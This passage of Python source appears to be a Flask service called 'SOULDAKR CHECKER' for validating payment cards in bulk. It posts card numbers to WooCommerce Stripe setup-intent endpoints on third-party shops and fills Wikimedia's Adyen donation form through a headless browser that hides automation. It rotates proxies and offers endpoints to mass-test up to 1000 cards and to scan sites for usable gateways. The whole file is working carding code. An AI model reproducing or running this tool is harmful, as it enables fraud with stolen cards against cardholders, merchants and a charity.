            'action': 'wc_stripe_create_and_confirm_setup_intent',
            'wc-stripe-payment-method': payment_method_id,
            'wc-stripe-payment-type': 'card',
            '_ajax_nonce': nonce,
        },
        {
            'action': 'wc_stripe_create_setup_intent',
            'payment_method_id': payment_method_id,
            '_wpnonce': nonce,
        }
    ]

    for endpoint in endpoints:
        for data_payload in data_payloads:
            try:
                logger.debug(f"Trying endpoint: {endpoint['url']} with payload: {data_payload}")
                setup_response = session.post(
                    endpoint['url'],
                    params=endpoint.get('params', {}),
                    headers={
                        'User-Agent': user_agent,
                        'Referer': f'https://{domain}/my-account/add-payment-method/',
                        'accept': '*/*',
                        'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                        'origin': f'https://{domain}',
                        'x-requested-with': 'XMLHttpRequest',
                    },
                    data=data_payload,
                    timeout=15,
                    verify=False,
                    proxies=proxy_dict
                )
                                
                try:
                    setup_data = setup_response.json()
                    logger.debug(f"Setup response: {setup_data}")
                except:
                    setup_data = {'raw_response': setup_response.text}
                    logger.debug(f"Setup raw response: {setup_response.text}")
              
                if setup_data.get('success', False):
                    data_status = setup_data['data'].get('status')
                    if data_status == 'requires_action':
                        logger.debug("3D authentication required")
                        return {"Response": "3D", "Status": "Declined"}
                    elif data_status == 'succeeded':
                        logger.debug("Payment succeeded")
                        return {"Response": "Card Added ", "Status": "Approved"}
                    elif 'error' in setup_data['data']:
                        error_msg = setup_data['data']['error'].get('message', 'Unknown error')
                        logger.error(f"Payment error: {error_msg}")
                        return {"Response": error_msg, "Status": "Declined"}

                if not setup_data.get('success') and 'data' in setup_data and 'error' in setup_data['data']:
                    error_msg = setup_data['data']['error'].get('message', 'Unknown error')
                    logger.error(f"Payment error: {error_msg}")
                    return {"Response": error_msg, "Status": "Declined"}

                if setup_data.get('status') in ['succeeded', 'success']:
                    logger.debug("Payment succeeded")
                    return {"Response": "Card Added", "Status": "Approved"}

            except Exception as e:
                logger.error(f"Setup error: {e}")
                continue

    logger.error("All payment attempts failed")
    return {"Response": "All payment attempts failed", "Status": "Declined"}


# ==================== SITE TESTER FUNCTION ====================
def test_site_with_card(domain, proxy_dict):
    """Test site with hidden card"""
    try:
        stripe_key = get_stripe_key(domain, proxy_dict)
        if not stripe_key:
            return {
                "domain": domain,
                "working": False,
                "status": "NO_STRIPE",
                "response": "Site has no Stripe integration"
            }
        
        result = process_card_enhanced(domain, TEST_CARD, proxy_dict=proxy_dict)
        
        if result["Status"] == "Approved":
            return {
                "domain": domain,
                "working": True,
                "status": "LIVE",
                "response": result["Response"]
            }
        elif "insufficient" in result["Response"].lower():
            return {
                "domain": domain,
                "working": True,
                "status": "NO BALANCE",
                "response": result["Response"]
            }
        elif "3d" in result["Response"].lower() or "secure" in result["Response"].lower():
            return {
                "domain": domain,
                "working": True,
                "status": "3D",
                "response": result["Response"]
            }
        elif "declined" in result["Response"].lower():
            return {
                "domain": domain,
                "working": True,
                "status": "DECLINED",
                "response": result["Response"]
            }
        else:
            return {
                "domain": domain,
                "working": True,
                "status": "UNKNOWN",
                "response": result["Response"]
            }
            
    except Exception as e:
        return {
            "domain": domain,
            "working": False,
            "status": "DEAD",
            "response": str(e)
        }


# ==================== ADYEN / WIKIMEDIA (PLAYWRIGHT) ====================
def _parse_cc(cc: str):
    cc = (cc or "").strip()
    m = re.match(r'^(\d{13,19})\|(\d{1,2})\|(\d{2,4})\|(\d{3,4})$', cc)
    if not m:
        return None
    number, mm, yy, cvv = m.groups()
    if len(yy) == 4:
        yy = yy[2:]
    return number, mm.zfill(2), yy, cvv


def _classify_adyen(result_code: str, reason: str = ""):
    rc = (result_code or "").lower()
    reason_l = (reason or "").lower()
    if "authorised" in rc or "received" in rc or "authorised" in reason_l:
        return "CHARGED", f"Authorised ({reason or result_code})"
    if "refused" in rc or "declined" in rc or "refused" in reason_l or "not enough" in reason_l:
        return "DECLINED", f"Refused ({reason or result_code})"
    if "redirectshopper" in rc or "challengeshoper" in rc or "identifyshopper" in rc or "3d" in rc:
        return "APPROVED (3DS)", f"RedirectShopper/ChallengeShopper ({reason or result_code})"
    if "error" in rc:
        return "DECLINED", f"Error ({reason or result_code})"
    return "UNKNOWN", f"{result_code or 'no result'} {reason}".strip()


def _adyen_run_sync(url: str, ccx: str, proxy_url=None):
    result_holder = {}

    def _worker():
        try:
            result_holder["data"] = _adyen_run_async(url, ccx, proxy_url)
        except Exception as e:
            result_holder["data"] = {
                "status": "ERROR",
                "response": f"Adyen error: {e}",
                "resultCode": "",
                "reason": "",
                "redirectUrl": "",
                "thankyouUrl": ""
            }

    t = threading.Thread(target=_worker, daemon=True)
    t.start()
    t.join(timeout=150)
    if not result_holder.get("data"):
        return {
            "status": "ERROR",
            "response": "Adyen timeout (150s)",
            "resultCode": "",
            "reason": "",
            "redirectUrl": "",
            "thankyouUrl": ""
        }
    return result_holder["data"]


async def _adyen_run_async(url: str, ccx: str, proxy_url=None):
    from playwright.async_api import async_playwright

    parsed = _parse_cc(ccx)
    if not parsed:
        return {
            "status": "DECLINED",
            "response": "Invalid card format. Use NUMBER|MM|YY|CVV",
            "resultCode": "",
            "reason": "invalid_card_format",
            "redirectUrl": "",
            "thankyouUrl": ""
        }
    number, mm, yy, cvv = parsed
    proxy_conf = _parse_proxy_for_playwright(proxy_url) if proxy_url else None
    launch_args = [
        "--disable-blink-features=AutomationControlled",
        "--no-sandbox",
        "--disable-dev-shm-usage",
        "--disable-gpu",
    ]

    async with async_playwright() as p:
        browser = await p.chromium.launch(
            headless=True,
            args=launch_args,
            proxy=proxy_conf if proxy_conf else None
        )
        context = await browser.new_context(
            user_agent=UserAgent().random,
            viewport={"width": 1280, "height": 900},
            locale="en-US",
            timezone_id="America/New_York",
            ignore_https_errors=True,
        )
        page = await context.new_page()
        adyen_result = {"resultCode": "", "reason": "", "redirectUrl": "", "thankyouUrl": ""}

        async def handle_response(resp):
            try:
                u = resp.url
                if "checkoutshopper" in u and ("/payments" in u or "/payments/details" in u):
                    try:
                        body = await resp.text()
                        if "resultCode" in body:
                            try:
                                j = json.loads(body)
                                adyen_result["resultCode"] = j.get("resultCode", "") or adyen_result["resultCode"]
                                adyen_result["reason"] = j.get("refusalReason", "") or adyen_result["reason"]
                                adyen_result["redirectUrl"] = j.get("redirectUrl", "") or adyen_result["redirectUrl"]
                            except Exception:
                                m = re.search(r'"resultCode"\s*:\s*"([^"]+)"', body)
                                if m:
                                    adyen_result["resultCode"] = m.group(1)
                                m2 = re.search(r'"refusalReason"\s*:\s*"([^"]+)"', body)
                                if m2:
                                    adyen_result["reason"] = m2.group(1)
                    except Exception:
                        pass
            except Exception:
                pass

        page.on("response", lambda r: asyncio.create_task(handle_response(r)))

        try:
            await page.goto(url, wait_until="domcontentloaded", timeout=60000)
            await page.wait_for_timeout(3000)

            card_number_frame = None
            for _ in range(30):
                for fr in page.frames:
                    try:
                        name = (fr.name or "").lower()
                        furl = (fr.url or "").lower()
                        if "adyen" in name or "adyen" in furl or "securedfields" in furl or "checkoutshopper" in furl:
                            if await fr.query_selector("input[name='number'], input[data-fieldtype='encryptedCardNumber'], input[aria-label*='Card number']"):
                                card_number_frame = fr
                                break
                    except Exception:
                        continue
                if card_number_frame:
                    break
                await page.wait_for_timeout(500)

            if not card_number_frame:
                return {
                    "status": "ERROR",
                    "response": "No se encontró el iframe de tarjeta de Adyen",
                    "resultCode": "",
                    "reason": "no_adyen_iframe",
                    "redirectUrl": "",
                    "thankyouUrl": ""
                }

            num_sel = "input[name='number'], input[data-fieldtype='encryptedCardNumber'], input[aria-label*='Card number'], input[autocomplete='cc-number']"
            num_input = await card_number_frame.wait_for_selector(num_sel, timeout=15000)
            await num_input.click()
            await num_input.fill(number)

            exp_sel = "input[name='expiryDate'], input[data-fieldtype='encryptedExpiryDate'], input[aria-label*='Expiration'], input[placeholder*='MM'], input[autocomplete='cc-exp']"
            exp_input = await card_number_frame.wait_for_selector(exp_sel, timeout=10000)
            await exp_input.click()
            await exp_input.fill(f"{mm}/{yy}")

            cvv_sel = "input[name='cvc'], input[data-fieldtype='encryptedSecurityCode'], input[aria-label*='Security'], input[autocomplete='cc-csc']"
            cvv_input = await card_number_frame.wait_for_selector(cvv_sel, timeout=10000)
            await cvv_input.click()
            await cvv_input.fill(cvv)

            try:
                name_input = await card_number_frame.query_selector("input[name='holderName'], input[autocomplete='cc-name']")
                if name_input:
                    await name_input.fill("John Doe")
            except Exception:
                pass

            await page.wait_for_timeout(1500)

            donate_clicked = False
            for sel in [
                "button:has-text('Donate')",
                "button:has-text('Donar')",
                "button:has-text('Contribute')",
                "input[type='submit'][value*='Donate']",
                "button[type='submit']"
            ]:
                try:
                    btn = await page.wait_for_selector(sel, timeout=4000)
                    if btn:
                        await btn.click()
                        donate_clicked = True
                        break
                except Exception:
                    continue

            if not donate_clicked:
                return {
                    "status": "ERROR",
                    "response": "No se encontró el botón Donate",
                    "resultCode": "",
                    "reason": "no_donate_button",
                    "redirectUrl": "",
                    "thankyouUrl": ""
                }

            for _ in range(30):
                await page.wait_for_timeout(1000)
                cur_url = page.url
                if "thankyou.wikipedia.org" in cur_url or "thankyou" in cur_url:
                    adyen_result["thankyouUrl"] = cur_url
                    break
                if adyen_result["resultCode"]:
                    if adyen_result["redirectUrl"]:
                        await page.wait_for_timeout(1500)
                        if "thankyou" in page.url:
                            adyen_result["thankyouUrl"] = page.url
                            break
                        try:
                            await page.goto(adyen_result["redirectUrl"], wait_until="domcontentloaded", timeout=30000)
                            await page.wait_for_timeout(2000)
                            if "thankyou" in page.url:
                                adyen_result["thankyouUrl"] = page.url
                            break
                        except Exception:
                            break
                    break

            final_url = page.url
            if not adyen_result["thankyouUrl"] and "thankyou" in final_url:
                adyen_result["thankyouUrl"] = final_url

            page_text = ""
            if not adyen_result["resultCode"]:
                try:
                    page_text = await page.inner_text("body")
                except Exception:
                    page_text = ""

            rc = adyen_result["resultCode"]
            reason = adyen_result["reason"]
            if not rc and page_text:
                if "thank" in page_text.lower() and "donation" in page_text.lower():
                    rc = "Authorised"
                elif "refused" in page_text.lower() or "declined" in page_text.lower():
                    rc = "Refused"
                    m = re.search(r'(?i)(refused[^\.]{0,120}|declined[^\.]{0,120})', page_text)
                    if m:
                        reason = m.group(1)

            status, resp = _classify_adyen(rc, reason)
            return {
                "status": status,
                "response": resp,
                "resultCode": rc,
                "reason": reason,
                "redirectUrl": adyen_result["redirectUrl"],
                "thankyouUrl": adyen_result["thankyouUrl"]
            }

        except Exception as e:
            logger.error(f"[ady] exception: {e}")
            return {
                "status": "ERROR",
                "response": f"Adyen exception: {e}",
                "resultCode": adyen_result.get("resultCode", ""),
                "reason": adyen_result.get("reason", ""),
                "redirectUrl": adyen_result.get("redirectUrl", ""),
                "thankyouUrl": adyen_result.get("thankyouUrl", "")
            }
        finally:
            try:
                await browser.close()
            except Exception:
                pass


# ==================== API ENDPOINTS ====================
def _valid_key(key):
    return key in ("souldakr_2026", "afuona_2026")


@app.route('/')
def home():
    return render_template_string(HTML_TEMPLATE)


@app.route('/process')
def process_request():
    try:
        key = request.args.get('key')
        domain = request.args.get('site')
        cc = request.args.get('cc')
        proxy_str = request.args.get('proxy')
        
        logger.debug(f"Process request: key={key}, domain={domain}, cc={cc}, proxy={proxy_str}")
        
        if not _valid_key(key):
            return jsonify({"error": "Invalid API key"}), 401
        
        if not domain:
            return jsonify({"error": "Missing domain"}), 400
        
        if not cc:
            return jsonify({"error": "Missing card"}), 400
        
        if not proxy_str:
            proxy_str = _pick_proxy()
            if not proxy_str:
                return jsonify({"error": "No proxies available in pool"}), 400
        
        domain = domain.replace('https://', '').replace('http://', '').split('/')[0]
        
        if not re.match(r'^\d{13,19}\|\d{1,2}\|\d{2,4}\|\d{3,4}$', cc):
            return jsonify({"error": "Invalid card format. Use: NUMBER|MM|YY|CVV"}), 400
        
        proxy_dict = parse_proxy_format(proxy_str)
        if not proxy_dict:
            return jsonify({"error": "Invalid proxy format"}), 400
        
        result = process_card_enhanced(domain, cc, proxy_dict=proxy_dict)
        _r = (result.get("Response") or "").lower()
        if any(w in _r for w in ["proxy", "connection", "timed out", "timeout", "ssl"]):
            _mark_dead(proxy_str, _r[:80])
        
        return jsonify({
            "Response": result.get("Response", "Unknown"),
            "Status": result.get("Status", "Unknown")
        })
        
    except Exception as e:
        logger.error(f"Process request error: {e}")
        return jsonify({"error": str(e)}), 500


@app.route('/test_site')
def test_site_request():
    try:
        key = request.args.get('key')
        domain = request.args.get('site')
        proxy_str = request.args.get('proxy')
        
        if not _valid_key(key):
            return jsonify({"error": "Invalid API key"}), 401
        
        if not domain:
            return jsonify({"error": "Missing domain"}), 400
        
        if not proxy_str:
            proxy_str = _pick_proxy()
            if not proxy_str:
                return jsonify({"error": "No proxies available in pool"}), 400
        
        domain = domain.replace('https://', '').replace('http://', '').split('/')[0]
        
        proxy_dict = parse_proxy_format(proxy_str)
        if not proxy_dict:
            return jsonify({"error": "Invalid proxy format"}), 400
        
        result = test_site_with_card(domain, proxy_dict)
        
        return jsonify(result)
        
    except Exception as e:
        logger.error(f"Test site error: {e}")
        return jsonify({"error": str(e)}), 500


@app.route('/test_sites')
def test_sites_request():
    try:
        key = request.args.get('key')
        sites_param = request.args.get('sites')
        proxy_str = request.args.get('proxy')
        
        if not _valid_key(key):
            return jsonify({"error": "Invalid API key"}), 401
        
        if not sites_param:
            return jsonify({"error": "Missing sites"}), 400
        
        if not proxy_str:
            proxy_str = _pick_proxy()
            if not proxy_str:
                return jsonify({"error": "No proxies available in pool"}), 400
        
        domains = sites_param.split(',')[:50]
        
        proxy_dict = parse_proxy_format(proxy_str)
        if not proxy_dict:
            return jsonify({"error": "Invalid proxy format"}), 400
        
        results = []
        working_sites = []
        
        for domain in domains:
            domain = domain.strip()
            result = test_site_with_card(domain, proxy_dict)
            results.append(result)
            if result.get("working"):
                working_sites.append(result)
        
        selected = working_sites[0]["domain"] if working_sites else None
        
        return jsonify({
            "results": results,
            "selected": selected,
            "stats": {
                "total": len(results),
                "working": len(working_sites)
            }
        })
        
    except Exception as e:
        logger.error(f"Test sites error: {e}")
        return jsonify({"error": str(e)}), 500


@app.route('/mass')
def mass_request():
    try:
        key = request.args.get('key')
        domain = request.args.get('site')
        proxy_str = request.args.get('proxy')
        cards_param = request.args.get('cards')
        
        if not _valid_key(key):
            return jsonify({"error": "Invalid API key"}), 401
        
        if not domain:
            return jsonify({"error": "Missing domain"}), 400
        
        if not cards_param:
            return jsonify({"error": "Missing cards"}), 400
        
        if not proxy_str:
            proxy_str = _pick_proxy()
            if not proxy_str:
                return jsonify({"error": "No proxies available in pool"}), 400
        
        domain = domain.replace('https://', '').replace('http://', '').split('/')[0]
        cards = cards_param.split(',')[:1000]
        
        proxy_dict = parse_proxy_format(proxy_str)
        if not proxy_dict:
            return jsonify({"error": "Invalid proxy format"}), 400
        
        results = []
        approved = 0
        declined = 0
        threed = 0
        
        for card in cards:
            card = card.strip()
            result = process_card_enhanced(domain, card, proxy_dict=proxy_dict)
            
            if result.get("Status") == "Approved":
                approved += 1
            elif "3d" in result.get("Response", "").lower() or "secure" in result.get("Response", "").lower():
                threed += 1
            else:
                declined += 1
            
            results.append({
                "card": card,
                "response": result.get("Response", "Unknown"),
                "status": result.get("Status", "Unknown")
            })
        
        return jsonify({
            "results": results,
            "stats": {
                "total": len(results),
                "approved": approved,
                "declined": declined,
                "threed": threed
            }
        })
        
    except Exception as e:
        logger.error(f"Mass request error: {e}")
        return jsonify({"error": str(e)}), 500


@app.route('/test_proxy')
def test_proxy_endpoint():
    proxy_str = request.args.get('proxy')
    
    if not proxy_str:
        return jsonify({"error": "Missing proxy parameter"}), 400
    
    proxy_dict = parse_proxy_format(proxy_str)
    if not proxy_dict:
        return jsonify({"error": "Invalid proxy format"}), 400
    
    is_working, result = test_proxy(proxy_dict)
    
    if is_working:
        return jsonify({
            "success": True,
            "ip": result,
            "proxy": proxy_str
        })
    else:
        return jsonify({
            "success": False,
            "error": f"Proxy test failed: {result}"
        }), 400


@app.route('/ady')
def ady_request():
    try:
        key = request.args.get('key')
        url = request.args.get('url')
        cc = request.args.get('cc')
        proxy_str = request.args.get('proxy')

        if not _valid_key(key):
            return jsonify({"error": "Invalid API key"}), 401
        if not url:
            return jsonify({"error": "Missing url"}), 400
        if not cc:
            return jsonify({"error": "Missing cc"}), 400

        proxy_used = proxy_str if proxy_str else _pick_proxy()
        result = _adyen_run_sync(url, cc, proxy_used)

        r_text = (result.get("response") or "").lower()
        if proxy_used and any(w in r_text for w in ["proxy", "connection", "timed out", "timeout", "net::err", "ns_error"]):
            _mark_dead(proxy_used, r_text[:80])

        return jsonify({
            "status": result.get("status", "UNKNOWN"),
            "response": result.get("response", ""),
            "resultCode": result.get("resultCode", ""),
            "reason": result.get("reason", ""),
            "redirectUrl": result.get("redirectUrl", ""),
            "thankyouUrl": result.get("thankyouUrl", ""),
            "proxy": proxy_used or "DIRECT"
        })
    except Exception as e:
        logger.error(f"Adyen request error: {e}")
        return jsonify({"error": str(e)}), 500


@app.route('/health')
def health_check():
    return jsonify({"status": "healthy", "proxy_pool": len(_PROXY_POOL), "dead": len(_DEAD_PROXIES)}), 200


@app.errorhandler(404)
def not_found(error):
    return jsonify({"error": "Endpoint not found"}), 404


@app.errorhandler(500)
def internal_error(error):
    return jsonify({"error": "Internal server error"}), 500


if __name__ == '__main__':
    port = int(os.environ.get('PORT', 8000))
    print("🔥 SOULDAKR CHECKER - Advanced Payment Gateway 🔥")
    print("=" * 60)
    print(f"🚀 Running on port: {port}")
    print(f"📱 Telegram: https://t.me/souldakr")
    print(f"👑 Developer: SOULDAKR")
    print(f"🔑 API Key: souldakr_2026")
    print("=" * 60)
    app.run(host='127.0.0.1', port=port, debug=False)